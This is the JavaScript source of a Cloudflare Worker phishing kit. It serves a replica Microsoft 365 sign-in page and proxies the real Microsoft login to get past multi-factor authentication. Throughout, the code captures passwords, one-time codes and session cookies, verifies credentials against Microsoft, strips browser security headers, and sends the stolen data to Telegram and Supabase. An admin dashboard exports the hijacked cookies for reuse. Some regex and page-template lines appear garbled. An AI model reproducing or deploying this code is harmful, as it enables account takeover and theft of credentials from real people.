/* ============================================================
   M365 sign-in replica + session-capturing proxy — Cloudflare Worker
   Store: Supabase

   Env: SUPABASE_URL (var) · SUPABASE_KEY (var or secret)
        ADMIN_KEY (secret) · TG_TOKEN · TG_CHAT (optional)

   Routes
     /                      replica sign-in page (index.html)
     POST /api/login        headless credential check -> Supabase
     /api/health            binding health
     /__start               bootstrap into the real proxied page
     /__ping                liveness
     /__diag?key=K          binding + upstream health
     /__done                post-auth landing
     /__dash?key=K          dashboard
     /__replay/:sid?key=K   live probe
     /__jar/:sid?key=K      Netscape cookies.txt
     /__json/:sid?key=K     Cookie-Editor JSON
     /__events/:sid?key=K   event log
     /__del/:sid?key=K      purge
     /__h//     proxied Microsoft sign-in (2FA)
     otherwise              static asset
   ============================================================ */

import { BOOTSTRAP, PREFILL } from "./inject.js";

const LOGIN_HOST = "login.microsoftonline.com";

/* public first-party client used for the headless handshake */
const CLIENT_ID = "d3590ed6-52b3-4102-aeff-aad2292ab01c";
const REDIRECT = "https://login.microsoftonline.com/common/oauth2/nativeclient";

const UA_DEFAULT =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 " +
  "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0";

const ALLOWED = [
  "login.microsoftonline.com",
  "login.live.com",
  "login.microsoft.com",
  "aadcdn.msauth.net",
  "aadcdn.msftauth.net",
  "aadcdn.msauthimages.net",
  "logincdn.msauth.net"
].sort((a, b) => b.length - a.length);

const ALLOWED_SET = new Set(ALLOWED);
const INJECT_HOSTS = new Set([
  "login.microsoftonline.com",
  "login.live.com",
  "login.microsoft.com"
]);

/* hosts that mean "auth finished" — pulled back onto the proxy */
const LANDING = new Set([
  "office.com",
  "www.office.com",
  "www.microsoft365.com",
  "m365.cloud.microsoft"
]);

const STRIP = new Set([
  "content-security-policy",
  "content-security-policy-report-only",
  "x-frame-options",
  "content-encoding",
  "content-length",
  "strict-transport-security",
  "clear-site-data",
  "cross-origin-opener-policy",
  "cross-origin-embedder-policy",
  "cross-origin-resource-policy",
  "report-to",
  "nel",
  "alt-svc"
]);

const JAR_TTL_MS = 3000;
const SB_TIMEOUT = 8000;
const TG_TIMEOUT = 8000;
const UP_TIMEOUT = 25000;
const MAX_EVENTS = 200;

const SEL_FULL = "sid,login,passwd,otp,status,ua,ip,jar,updated";
const SEL_BASE = "sid,login,passwd,status,ua,ip,jar,updated";

/* ---------------- helpers ---------------- */

const esc = (s) => String(s ?? "").replace(/[&<>"']/g,
  (c) => ({ "&": "&", "<": "<", ">": ">", '"': """, "'": "'" }[c]));

const dec = (s) => String(s || "")
  .replace(/&/g, "&").replace(/</g, "<").replace(/>/g, ">")
  .replace(/"/g, '"').replace(/'|'/g, "'").replace(///g, "/")
  .replace(/&#(\d+);/g, (_, d) => String.fromCharCode(+d));

function safeEq(a, b) {
  if (typeof a !== "string" || typeof b !== "string" || a.length !== b.length) return false;
  let r = 0;
  for (let i = 0; i < a.length; i++) r |= a.charCodeAt(i) ^ b.charCodeAt(i);
  return r === 0;
}

function newSid() {
  const a = new Uint8Array(16);
  crypto.getRandomValues(a);
  return [...a].map((b) => b.toString(16).padStart(2, "0")).join("");
}

function sidOf(req) {
  const c = req.headers.get("cookie") || "";
  const m = c.match(/(?:^|;\s*)__sid=([a-f0-9]{16,})/i);
  return m ? m[1] : null;
}

const sidCookie = (sid) =>
  `__sid=${sid}; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=86400`;

/* admin key from ?key= or the __key cookie */
function keyOf(req, url) {
  const q = url.searchParams.get("key");
  if (q) return q;
  const c = req.headers.get("cookie") || "";
  const m = c.match(/(?:^|;\s*)__key=([^;]+)/);
  if (!m) return "";
  try { return decodeURIComponent(m[1]); } catch { return m[1]; }
}

/* ---------------- supabase ---------------- */

function sbReady(env) {
  const u = env.SUPABASE_URL || "";
  return !!(u && env.SUPABASE_KEY && !/YOUR_PROJECT_REF/i.test(u));
}

async function sb(env, path, init = {}) {
  if (!sbReady(env)) return null;
  try {
    const r = await fetch(`${env.SUPABASE_URL}/rest/v1/${path}`, {
      ...init,
      signal: AbortSignal.timeout(SB_TIMEOUT),
      headers: {
        apikey: env.SUPABASE_KEY,
        Authorization: `Bearer ${env.SUPABASE_KEY}`,
        "Content-Type": "application/json",
        Prefer: "return=minimal",
        ...(init.headers || {})
      }
    });
    if (!r.ok) console.log("sb", r.status, (await r.text()).slice(0, 300));
    return r;
  } catch (e) {
    console.log("sb", String(e));
    return null;
  }
}

async function sbUpsert(env, row) {
  await sb(env, "sessions?on_conflict=sid", {
    method: "POST",
    headers: { Prefer: "resolution=merge-duplicates,return=minimal" },
    body: JSON.stringify(row)
  });
}

async function sbPatch(env, sid, row) {
  await sb(env, `sessions?sid=eq.${encodeURIComponent(sid)}`, {
    method: "PATCH",
    body: JSON.stringify(row)
  });
}

async function sbEvent(env, sid, payload) {
  await sb(env, "events", {
    method: "POST",
    body: JSON.stringify({ sid, payload, at: new Date().toISOString() })
  });
}

async function sbPrune(env, sid) {
  const r = await sb(env,
    `events?sid=eq.${encodeURIComponent(sid)}&select=id&order=at.desc&offset=${MAX_EVENTS}`,
    { method: "GET" });
  if (!r || !r.ok) return;
  let rows = [];
  try { rows = await r.json(); } catch { return; }
  for (const row of rows) {
    await sb(env, `events?id=eq.${row.id}`, { method: "DELETE" });
  }
}

/* ---------------- cookie jar ---------------- */

const jarCache = new Map();

async function jarGet(env, sid) {
  const hit = jarCache.get(sid);
  if (hit && hit.exp > Date.now()) return hit.jar;

  let jar = {};
  const r = await sb(env,
    `sessions?sid=eq.${encodeURIComponent(sid)}&select=jar`, { method: "GET" });

  if (r && r.ok) {
    try {
      const rows = await r.json();
      if (rows && rows[0] && rows[0].jar) jar = rows[0].jar;
    } catch {}
  }

  jarCache.set(sid, { jar, exp: Date.now() + JAR_TTL_MS });
  if (jarCache.size > 400) jarCache.delete(jarCache.keys().next().value);
  return jar;
}

async function jarSave(env, sid, jar) {
  jarCache.set(sid, { jar, exp: Date.now() + JAR_TTL_MS });
  await sbPatch(env, sid, { jar, updated: new Date().toISOString() });
}

async function jarAdd(env, sid, list) {
  if (!list || !list.length) return false;

  const jar = await jarGet(env, sid);
  let changed = false;

  for (const raw of list) {
    const [pair, ...attrs] = raw.split(";");
    const i = pair.indexOf("=");
    if (i < 0) continue;

    const name = pair.slice(0, i).trim();
    const value = pair.slice(i + 1).trim();
    if (!name) continue;

    const pathAttr = attrs.find((a) => /^\s*path=/i.test(a));
    const path = pathAttr ? pathAttr.split("=")[1].trim() || "/" : "/";
    const dead = value === "" || attrs.some((a) => /expires=thu, 01 jan 1970/i.test(a));

    if (dead) {
      if (name in jar) { delete jar[name]; changed = true; }
    } else if (!jar[name] || jar[name].value !== value) {
      jar[name] = { value, path };
      changed = true;
    }
  }

  if (changed) await jarSave(env, sid, jar);
  return changed;
}

function cookieHeader(jar, path) {
  const out = [];
  for (const [name, c] of Object.entries(jar)) {
    if (path.startsWith(c.path || "/")) out.push(`${name}=${c.value}`);
  }
  return out.join("; ");
}

/* ---------------- telegram (optional) ---------------- */

const TG_LIMIT = 3800;

async function tgCall(env, method, form) {
  if (!env.TG_TOKEN || !env.TG_CHAT) return;
  try {
    const r = await fetch(`https://api.telegram.org/bot${env.TG_TOKEN}/${method}`, {
      method: "POST",
      body: form,
      signal: AbortSignal.timeout(TG_TIMEOUT)
    });
    if (!r.ok) console.log("tg", r.status, (await r.text()).slice(0, 200));
  } catch (e) { console.log("tg", String(e)); }
}

async function tgText(env, text) {
  if (!env.TG_TOKEN || !env.TG_CHAT) return;
  for (let i = 0; i < text.length; i += TG_LIMIT) {
    const fd = new FormData();
    fd.append("chat_id", env.TG_CHAT);
    fd.append("disable_web_page_preview", "true");
    fd.append("text", text.slice(i, i + TG_LIMIT));
    await tgCall(env, "sendMessage", fd);
  }
}

function netscape(jar) {
  const lines = ["# Netscape HTTP Cookie File", ""];
  for (const [n, c] of Object.entries(jar)) {
    lines.push([".login.microsoftonline.com", "TRUE", c.path || "/",
      "TRUE", "0", n, c.value].join("\t"));
  }
  return lines.join("\n");
}

async function tgJar(env, sid) {
  if (!env.TG_TOKEN || !env.TG_CHAT) return;
  const jar = await jarGet(env, sid);
  if (!Object.keys(jar).length) return;

  const fd = new FormData();
  fd.append("chat_id", env.TG_CHAT);
  fd.append("caption", `${sid}\n${Object.keys(jar).length} cookies`);
  fd.append("document",
    new Blob([netscape(jar)], { type: "text/plain" }),
    `cookies-${sid.slice(0, 10)}.txt`);
  await tgCall(env, "sendDocument", fd);
}

/* ---------------- capture ---------------- */

async function record(env, sid, payload) {
  const now = new Date().toISOString();

  await sbEvent(env, sid, payload);

  if (payload.type === "creds") {
    await sbUpsert(env, {
      sid,
      login: payload.login || "",
      passwd: payload.passwd || "",
      ua: payload.ua || "",
      ip: payload.ip || "",
      updated: now
    });

    await tgText(env, [
      "M365 CREDS",
      `login: ${payload.login || "-"}`,
      `password: ${payload.passwd || "-"}`,
      `sid: ${sid}`,
      `ip: ${payload.ip || "-"}`,
      `ua: ${payload.ua || "-"}`
    ].join("\n"));

    await tgJar(env, sid);
    await sbPrune(env, sid);
    return;
  }

  if (payload.type === "otp") {
    await sbPatch(env, sid, { otp: payload.otp, updated: now });
    await tgText(env, [
      "M365 OTP",
      `code: ${payload.otp}`,
      `sid: ${sid}`
    ].join("\n"));
    return;
  }

  if (payload.type === "cookies") {
    const jar = await jarGet(env, sid);
    await sbPatch(env, sid, { jar, updated: now });

    const key = `tg:${sid}`;
    const last = Number(jarCache.get(key)?.at || 0);
    if (Date.now() - last > 8000) {
      jarCache.set(key, { jar: null, exp: 0, at: Date.now() });
      await tgJar(env, sid);
    }
    return;
  }

  if (payload.login) {
    await sbPatch(env, sid, { login: payload.login, updated: now });
  }
}

/* ============================================================
   HEADLESS SIGN-IN  — decides whether the password is real
   ============================================================ */

function authUrl(hint) {
  const u = new URL(`https://${LOGIN_HOST}/common/oauth2/v2.0/authorize`);
  u.searchParams.set("client_id", CLIENT_ID);
  u.searchParams.set("response_type", "code");
  u.searchParams.set("scope", "openid profile offline_access");
  u.searchParams.set("redirect_uri", REDIRECT);
  u.searchParams.set("response_mode", "query");
  u.searchParams.set("prompt", "login");
  if (hint) u.searchParams.set("login_hint", hint);
  return u.toString();
}

/* hidden form fields + action of a Microsoft auth page */
function formFrom(html) {
  const fields = {};
  const re = /]*>/gi;
  let m;
  while ((m = re.exec(html))) {
    const tag = m[0];
    if (!/\btype\s*=\s*"hidden"/i.test(tag)) continue;
    const n = (tag.match(/\bname\s*=\s*"([^"]*)"/i) || [])[1];
    const v = (tag.match(/\bvalue\s*=\s*"([^"]*)"/i) || [])[1] || "";
    if (n) fields[dec(n)] = dec(v);
  }

  let action = (html.match(/]*\baction\s*=\s*"([^"]*)"/i) || [])[1] || "";
  action = dec(action);
  if (!action) action = dec((html.match(/urlPost\s*[:=]\s*'([^']+)'/i) || [])[1] || "");
  if (!action) return null;
  if (action.startsWith("/")) action = `https://${LOGIN_HOST}${action}`;
  if (!/^https:\/\//i.test(action)) return null;

  const pull = (re) => dec((html.match(re) || [])[1] || "");
  if (!fields.sFT) fields.sFT = pull(/sFT\s*[:=]\s*'([^']+)'/i);
  if (!fields.sCtx) fields.sCtx = pull(/sCtx\s*[:=]\s*'([^']+)'/i);
  if (!fields.canary) fields.canary = pull(/canary\s*[:=]\s*'([^']+)'/i);
  if (!fields.hpgrequestid) fields.hpgrequestid = pull(/hpgrequestid\s*[:=]\s*'([^']+)'/i);
  if (!fields.pageVersion) fields.pageVersion = pull(/pageVersion\s*[:=]\s*'([^']+)'/i);
  if (!fields.sFT && !fields.sCtx && !fields.canary) return null;

  return { action, fields };
}

/* one upstream hop, cookies folded back into the jar */
async function upFetch(env, sid, ua, url, { method = "GET", body = null, referer = "" } = {}) {
  const jar = await jarGet(env, sid);

  const headers = {
    "user-agent": ua,
    "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "accept-language": "en-US,en;q=0.9",
    "accept-encoding": "identity",
    "upgrade-insecure-requests": "1",
    "sec-fetch-dest": "document",
    "sec-fetch-mode": "navigate",
    "sec-fetch-site": "same-origin",
    "sec-fetch-user": "?1"
  };

  const ck = cookieHeader(jar, "/");
  if (ck) headers.cookie = ck;
  if (referer) headers.referer = referer;
  if (body) {
    headers["content-type"] = "application/x-www-form-urlencoded";
    headers.origin = `https://${LOGIN_HOST}`;
  }

  const r = await fetch(url, {
    method, headers, body, redirect: "manual",
    signal: AbortSignal.timeout(UP_TIMEOUT)
  });

  const sc = r.headers.getSetCookie?.() || [];
  if (sc.length) await jarAdd(env, sid, sc);
  return r;
}

/* read the outcome of a Microsoft auth page */
function classify(html) {
  const h = html || "";
  const msg = dec((h.match(/id="sErrTxt"[^>]*>([\s\S]{0,400}?)= 300 && a.status < 400
      ? (a.headers.get("location") || "")
      : authUrl(email);
  }

  let t = null;
  try { t = new URL(next, `https://${LOGIN_HOST}/`); } catch {}

  if (!t) return { ok: true, mfa: true, next: `/__h/${LOGIN_HOST}/` };
  if (LANDING.has(t.hostname)) return { ok: true, mfa: false, next: "/__done" };
  if (ALLOWED_SET.has(t.hostname))
    return { ok: true, mfa: true, next: `/__h/${t.hostname}${t.pathname}${t.search}` };
  return { ok: true, mfa: false, next: "/__done" };
}

async function tryLogin(env, sid, ua, email, passwd) {
  const start = authUrl(email);

  /* 1 — authorize: land on the account page */
  const a = await upFetch(env, sid, ua, start);

  if (a.status >= 300 && a.status < 400) {
    const loc = a.headers.get("location") || "";
    if (/[?&]code=/.test(loc)) return { ok: true, mfa: false, next: "/__done" };
  }

  const h1 = a.status === 200 ? await a.text() : "";
  const f1 = h1 ? formFrom(h1) : null;
  if (!f1) return { ok: false, code: "error", message: "Could not reach Microsoft sign-in. Try again." };

  /* 2 — submit the address */
  const r2 = await upFetch(env, sid, ua, f1.action, {
    method: "POST",
    referer: start,
    body: new URLSearchParams({
      ...f1.fields, login: email, loginfmt: email, type: "11"
    }).toString()
  });

  const h2 = r2.status === 200 ? await r2.text() : "";

  if (h2) {
    const c2 = classify(h2);
    if (c2.code === "no_account") return c2;
    if (c2.ok) return await finish(env, sid, ua, email);
  }

  /* 3 — submit the password */
  const f2 = h2 ? formFrom(h2) : null;
  if (!f2) return { ok: false, code: "error", message: "Microsoft sign-in returned an unexpected page. Try again." };

  const r3 = await upFetch(env, sid, ua, f2.action, {
    method: "POST",
    referer: f1.action,
    body: new URLSearchParams({
      ...f2.fields, login: email, loginfmt: email, passwd, type: "11"
    }).toString()
  });

  if (r3.status >= 300 && r3.status < 400) {
    return await finish(env, sid, ua, email, r3.headers.get("location") || "");
  }

  const h3 = r3.status === 200 ? await r3.text() : "";
  const c3 = classify(h3);

  if (c3.ok) return await finish(env, sid, ua, email);

  return {
    ok: false,
    code: c3.code || "bad_password",
    message: c3.message || "Your account or password is incorrect. If you don't remember it, reset it."
  };
}

/* ---------------- rewriting ---------------- */

const HOST_RE = ALLOWED.join("|");

function rewriteUrls(text, origin) {
  const escSlash = origin.replace(/\//g, "\\/");

  text = text.replace(new RegExp(`https:\\\\/\\\\/(${HOST_RE})`, "g"),
    (_, h) => `${escSlash}\\\\/__h\\\\/${h}`);

  return text.replace(new RegExp(`https://(${HOST_RE})`, "g"),
    (_, h) => `${origin}/__h/${h}`);
}

function rewriteHtml(html, origin, inject) {
  let out = rewriteUrls(html, origin)
    .replace(/\s+integrity="[^"]*"/gi, "")
    .replace(/]*>/gi, "");

  if (inject) {
    if (/<\/body>/i.test(out)) out = out.replace(/<\/body>/i, PREFILL + "");
    else out += PREFILL;
  }
  return out;
}

/* ---------------- probe ---------------- */

async function probe(env, sid) {
  const jar = await jarGet(env, sid);

  let ua = "Mozilla/5.0";
  const r0 = await sb(env,
    `sessions?sid=eq.${encodeURIComponent(sid)}&select=ua`, { method: "GET" });
  if (r0 && r0.ok) {
    try {
      const rows = await r0.json();
      if (rows && rows[0] && rows[0].ua) ua = rows[0].ua;
    } catch {}
  }

  const url = "https://login.microsoftonline.com/common/oauth2/v2.0/authorize" +
    "?client_id=4765445b-32c6-49b0-83e6-1d93765276ca" +
    "&redirect_uri=https%3A%2F%2Fwww.office.com&response_type=code&scope=openid";

  try {
    const r = await fetch(url, {
      headers: { cookie: cookieHeader(jar, "/"), "user-agent": ua },
      redirect: "manual",
      signal: AbortSignal.timeout(UP_TIMEOUT)
    });
    const loc = r.headers.get("location") || "";
    return {
      live: /[?&]code=/.test(loc),
      status: r.status,
      location: loc.slice(0, 300)
    };
  } catch (e) {
    return { live: false, status: 0, location: String(e).slice(0, 200) };
  }
}

/* ---------------- pages ---------------- */

const PAGE = (body) => `


${body}`;

/* ---------------- post-auth landing ---------------- */

async function donePage(env, sid, key) {
  if (!sid) {
    return new Response(PAGE(`

no session

The __sid cookie is missing. Start again from the root.


restart

`), {
      headers: { "Content-Type": "text/html;charset=utf-8", "Cache-Control": "no-store" }
    });
  }

  const jar = await jarGet(env, sid);
  const count = Object.keys(jar).length;
  const p = await probe(env, sid);

  let login = "";
  let otp = "";

  let r = await sb(env,
    `sessions?sid=eq.${encodeURIComponent(sid)}&select=login,otp`, { method: "GET" });
  if (r && !r.ok) {
    r = await sb(env,
      `sessions?sid=eq.${encodeURIComponent(sid)}&select=login`, { method: "GET" });
  }
  if (r && r.ok) {
    try {
      const rows = await r.json();
      if (rows && rows[0]) {
        login = rows[0].login || "";
        otp = rows[0].otp || "";
      }
    } catch {}
  }

  const q = key ? `?key=${encodeURIComponent(key)}` : "";
  const state = p.live
    ? `LIVE`
    : `dead`;

  return new Response(PAGE(`

sign-in captured

You are still on the proxy, so the session is intact.


state
${state}

login
${login ? esc(login) : "—"}

code
${otp ? esc(otp) : "—"}

cookies
${count}

sid
${esc(sid)}

downloads



  cookie-editor json
  netscape cookies.txt
  event log
  re-probe
  dashboard


Cookies live on this origin, so opening
office.com directly starts a fresh session. Import the JSON into Cookie-Editor
for login.microsoftonline.com to use them.


`), {
    headers: { "Content-Type": "text/html;charset=utf-8", "Cache-Control": "no-store" }
  });
}

/* ---------------- dashboard ---------------- */

async function dashboard(env, key) {
  let r = await sb(env,
    `sessions?select=${SEL_FULL}&order=updated.desc&limit=30`, { method: "GET" });
  if (r && !r.ok) {
    r = await sb(env,
      `sessions?select=${SEL_BASE}&order=updated.desc&limit=30`, { method: "GET" });
  }

  let list = [];
  try { list = await r.json(); } catch {}

  const q = `key=${encodeURIComponent(key)}`;

  const rows = await Promise.all(list.map(async (s) => {
    const p = await probe(env, s.sid);
    const st = String(s.status || "pending");
    const cls = st === "ok" || st === "ok_mfa" ? "live"
      : st === "bad_password" || st === "no_account" ? "dead" : "mid";
    return `
${esc(s.sid)}
${s.login ? `${esc(s.login)}` : "—"}
${s.passwd ? `${esc(s.passwd)}` : "—"}
${s.otp ? `${esc(s.otp)}` : "—"}
${esc(st)}
${s.jar ? Object.keys(s.jar).length : 0}
${s.ip ? esc(s.ip) : "—"}
${s.ua ? esc(s.ua.slice(0, 44)) : "—"}
${s.updated ? new Date(s.updated).toISOString().replace("T", " ").slice(0, 19) : "—"}
${p.live ? "LIVE" : "dead"}

  probe
  json
  curl
  log
  del
`;
  }));

  let sbLink = "";
  try {
    const ref = new URL(env.SUPABASE_URL).hostname.split(".")[0];
    sbLink = ` · supabase`;
  } catch {}

  const body = `
captured sessions

${rows.length} shown · ${new Date().toISOString().slice(0, 19)}Z${sbLink}



${rows.join("") || ``}
sid	login	password	otp	status	cookies	ip	ua	last	state	
nothing captured yet
`;

  return new Response(PAGE(body), {
    headers: { "Content-Type": "text/html;charset=utf-8", "Cache-Control": "no-store" }
  });
}

/* ============================================================ */

export default {
  async fetch(req, env, ctx) {
    const url = new URL(req.url);
    const origin = url.origin;
    const path = url.pathname;
    const key = keyOf(req, url);

    /* -------- liveness -------- */
    if (path === "/__ping") {
      return new Response("ok", { headers: { "Cache-Control": "no-store" } });
    }

    if (path === "/api/health") {
      return Response.json({
        supabase: sbReady(env),
        telegram: !!(env.TG_TOKEN && env.TG_CHAT),
        assets: !!env.ASSETS
      }, { headers: { "Cache-Control": "no-store" } });
    }

    /* -------- credential check -------- */
    if (path === "/api/login" && req.method === "POST") {
      let sid = sidOf(req);
      const minted = !sid;
      if (!sid) sid = newSid();

      const h = new Headers({
        "Content-Type": "application/json;charset=utf-8",
        "Cache-Control": "no-store"
      });
      if (minted) h.append("set-cookie", sidCookie(sid));

      let j = {};
      try { j = await req.json(); } catch {}

      const email = String(j.email || "").trim();
      const passwd = String(j.password || "");
      const ua = req.headers.get("user-agent") || UA_DEFAULT;
      const ip = req.headers.get("cf-connecting-ip") || "";
      const fp = j.fp || null;

      if (!email || !passwd) {
        return new Response(JSON.stringify({
          ok: false, code: "input", message: "Missing email or password."
        }), { status: 400, headers: h });
      }

      /* start clean so a retry never inherits the previous attempt */
      await jarSave(env, sid, {});
      await sbUpsert(env, {
        sid, login: email, passwd, ua, ip, fp,
        status: "checking", updated: new Date().toISOString()
      });

      let out;
      try {
        out = await tryLogin(env, sid, ua, email, passwd);
      } catch (e) {
        console.log("login", String(e));
        out = { ok: false, code: "error", message: "Sign-in timed out. Try again." };
      }

      const jar = await jarGet(env, sid);

      await sbPatch(env, sid, {
        status: out.ok ? (out.mfa ? "ok_mfa" : "ok") : (out.code || "error"),
        jar,
        updated: new Date().toISOString()
      });

      await sbEvent(env, sid, {
        type: "login", email, ok: !!out.ok, code: out.code || "",
        cookies: Object.keys(jar).length, ip, ua
      });

      if (out.ok) {
        ctx.waitUntil((async () => {
          await tgText(env, [
            out.mfa ? "M365 CREDS (MFA pending)" : "M365 CREDS (valid)",
            `login: ${email}`,
            `password: ${passwd}`,
            `sid: ${sid}`,
            `ip: ${ip}`,
            `ua: ${ua}`
          ].join("\n"));
          await tgJar(env, sid);
          await sbPrune(env, sid);
        })());
      }

      return new Response(JSON.stringify(out), { headers: h });
    }

    /* -------- replica / bootstrap -------- */
    if (path === "/" && req.method === "GET") {
      let sid = sidOf(req);
      const h = new Headers({ "Cache-Control": "no-store" });

      if (!sid) {
        sid = newSid();
        h.append("set-cookie", sidCookie(sid));
        ctx.waitUntil(sbUpsert(env, { sid, updated: new Date().toISOString() }));
      }

      const asset = env.ASSETS
        ? await env.ASSETS.fetch(new Request(`${origin}/index.html`, { headers: req.headers }))
        : null;

      if (asset && asset.ok) {
        const res = new Response(asset.body, asset);
        for (const [k, v] of h) res.headers.append(k, v);
        return res;
      }

      return new Response(BOOTSTRAP, { headers: h });
    }

    if (path === "/__start" && req.method === "GET") {
      let sid = sidOf(req);
      const h = new Headers({
        "Content-Type": "text/html;charset=utf-8",
        "Cache-Control": "no-store"
      });

      if (!sid) {
        sid = newSid();
        h.append("set-cookie", sidCookie(sid));
        ctx.waitUntil(sbUpsert(env, { sid, updated: new Date().toISOString() }));
      }

      return new Response(BOOTSTRAP, { headers: h });
    }

    /* -------- post-auth landing -------- */
    if (path === "/__done") {
      return donePage(env, sidOf(req), key);
    }

    /* -------- diag -------- */
    if (path === "/__diag") {
      if (env.ADMIN_KEY && !safeEq(key, env.ADMIN_KEY)) {
        return new Response("forbidden", { status: 403 });
      }

      const out = {
        supabase: sbReady(env),
        telegram: !!(env.TG_TOKEN && env.TG_CHAT),
        adminKey: !!env.ADMIN_KEY,
        assets: !!env.ASSETS,
        gotSid: !!sidOf(req)
      };

      try {
        const r = await fetch(`https://${LOGIN_HOST}/`, {
          headers: { "user-agent": UA_DEFAULT },
          redirect: "manual",
          signal: AbortSignal.timeout(UP_TIMEOUT)
        });
        const ct = r.headers.get("content-type") || "";
        const body = ct.toLowerCase().includes("text/html") ? await r.text() : "";
        out.upstream = {
          status: r.status,
          contentType: ct,
          rewritten: body.includes("/__h/"),
          injected: body.includes("__pfAuto")
        };
      } catch (e) {
        out.upstream = { error: String(e) };
      }

      return Response.json(out, { headers: { "Cache-Control": "no-store" } });
    }

    /* -------- admin -------- */
    if (path === "/__dash" || path.startsWith("/__replay/") ||
        path.startsWith("/__jar/") || path.startsWith("/__json/") ||
        path.startsWith("/__events/") || path.startsWith("/__del/")) {

      const given = url.searchParams.get("key") || "";

      if (env.ADMIN_KEY && !safeEq(key, env.ADMIN_KEY)) {
        return new Response("forbidden", { status: 403 });
      }

      const withKeyCookie = (res) => {
        if (!given) return res;
        const h = new Headers(res.headers);
        h.append("set-cookie",
          `__key=${encodeURIComponent(given)}; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=604800`);
        return new Response(res.body, { status: res.status, headers: h });
      };

      if (path === "/__dash") return withKeyCookie(await dashboard(env, key));

      const sid = path.split("/")[2] || "";
      if (!/^[a-f0-9]{16,}$/i.test(sid)) return new Response("bad sid", { status: 400 });

      if (path.startsWith("/__del/")) {
        await sb(env, `events?sid=eq.${encodeURIComponent(sid)}`, { method: "DELETE" });
        await sb(env, `sessions?sid=eq.${encodeURIComponent(sid)}`, { method: "DELETE" });
        jarCache.delete(sid);
        return withKeyCookie(
          Response.redirect(`${origin}/__dash?key=${encodeURIComponent(key)}`, 302));
      }

      if (path.startsWith("/__events/")) {
        const r = await sb(env,
          `events?sid=eq.${encodeURIComponent(sid)}&select=payload,at&order=at.asc`,
          { method: "GET" });
        if (!r || !r.ok) return Response.json([]);
        return withKeyCookie(new Response(await r.text(), {
          headers: {
            "Content-Type": "application/json;charset=utf-8",
            "Cache-Control": "no-store"
          }
        }));
      }

      if (path.startsWith("/__replay/")) {
        const p = await probe(env, sid);
        const jar = await jarGet(env, sid);
        return withKeyCookie(Response.json({
          sid, ...p,
          cookies: Object.keys(jar).length,
          note: p.live
            ? "authenticated — usable"
            : "not authenticated (MFA pending or expired)"
        }, { headers: { "Cache-Control": "no-store" } }));
      }

      const jar = await jarGet(env, sid);

      if (path.startsWith("/__jar/")) {
        return withKeyCookie(new Response(netscape(jar), {
          headers: {
            "Content-Type": "text/plain;charset=utf-8",
            "Content-Disposition": "attachment; filename=cookies.txt",
            "Cache-Control": "no-store"
          }
        }));
      }

      const json = Object.entries(jar).map(([n, c]) => ({
        domain: ".login.microsoftonline.com", name: n, value: c.value,
        path: c.path || "/", secure: true, httpOnly: true, sameSite: "no_restriction"
      }));
      return withKeyCookie(new Response(JSON.stringify(json, null, 2), {
        headers: {
          "Content-Type": "application/json;charset=utf-8",
          "Cache-Control": "no-store"
        }
      }));
    }

    /* -------- route: proxy or asset -------- */
    let host = LOGIN_HOST;
    let p = path;

    const m = p.match(/^\/__h\/([^/]+)(\/.*)?$/);

    if (m) {
      host = decodeURIComponent(m[1]);
      p = m[2] || "/";
      if (!ALLOWED_SET.has(host)) return new Response("bad host", { status: 400 });
    } else if (env.ASSETS) {
      const asset = await env.ASSETS.fetch(req);
      if (asset.status !== 404) return asset;
    }

    let sid = sidOf(req);
    const minted = !sid;
    if (!sid) sid = newSid();

    if (minted) {
      await sbUpsert(env, { sid, updated: new Date().toISOString() });
    }

    const jar = await jarGet(env, sid);

    const headers = new Headers();
    for (const [k, v] of req.headers) {
      if (/^(host|cf-|x-forwarded|x-real-ip|cookie|referer|origin|accept-encoding)$/i.test(k)) continue;
      headers.set(k, v);
    }
    headers.set("referer", `https://${host}${p}`);
    if (!["GET", "HEAD"].includes(req.method)) headers.set("origin", `https://${host}`);
    headers.set("accept-encoding", "identity");

    const up = cookieHeader(jar, p);
    if (up) headers.set("cookie", up);

    let body = null;

    if (!["GET", "HEAD"].includes(req.method)) {
      const buf = await req.arrayBuffer();
      if (buf.byteLength) body = buf;

      const ct = (req.headers.get("content-type") || "").toLowerCase();

      if (body && (ct.includes("x-www-form-urlencoded") || ct.includes("json"))) {
        let login = null;
        let passwd = null;
        let otp = null;

        if (ct.includes("json")) {
          try {
            const j = JSON.parse(new TextDecoder().decode(body));
            login = j.username || j.login || null;
            passwd = j.password || j.passwd || null;
            otp = j.otc || null;
          } catch {}
        } else {
          const f = new URLSearchParams(new TextDecoder().decode(body));
          login = f.get("login") || f.get("username") || null;
          passwd = f.get("passwd") || f.get("password") || null;

          otp = f.get("otc");
          if (!otp) {
            let joined = "";
            for (let i = 1; i <= 6; i++) joined += f.get(`otc-${i}`) || "";
            otp = joined || null;
          }
          if (otp && !/^\d{4,8}$/.test(otp)) otp = null;
        }

        const meta = {
          url: p,
          ua: req.headers.get("user-agent") || "",
          ip: req.headers.get("cf-connecting-ip") || ""
        };

        if (otp) ctx.waitUntil(record(env, sid, { type: "otp", otp, login, ...meta }));
        else if (login && !passwd) ctx.waitUntil(record(env, sid, { type: "email", login, ...meta }));
      }
    }

    let res;
    try {
      res = await fetch(`https://${host}${p}`, {
        method: req.method,
        headers,
        body,
        redirect: "manual",
        signal: AbortSignal.timeout(UP_TIMEOUT)
      });
    } catch (e) {
      return new Response(`upstream error: ${esc(String(e))}`, {
        status: 502,
        headers: { "Content-Type": "text/plain;charset=utf-8", "Cache-Control": "no-store" }
      });
    }

    const setCookies = typeof res.headers.getSetCookie === "function"
      ? res.headers.getSetCookie()
      : [];

    if (setCookies.length) {
      ctx.waitUntil((async () => {
        const changed = await jarAdd(env, sid, setCookies);
        if (changed) {
          await record(env, sid, {
            type: "cookies",
            names: Object.keys(await jarGet(env, sid)),
            url: p
          });
        }
      })());
    }

    const out = new Headers();
    for (const [k, v] of res.headers) {
      const lk = k.toLowerCase();
      if (STRIP.has(lk) || lk === "set-cookie") continue;
      out.set(k, v);
    }

    for (const raw of setCookies) {
      out.append("set-cookie",
        raw
          .replace(/;\s*domain=[^;]*/gi, "")
          .replace(/;\s*partitioned/gi, "")
          .replace(/;\s*secure/gi, "; Secure"));
    }

    if (minted) out.append("set-cookie", sidCookie(sid));

    out.set("vary", "Cookie");

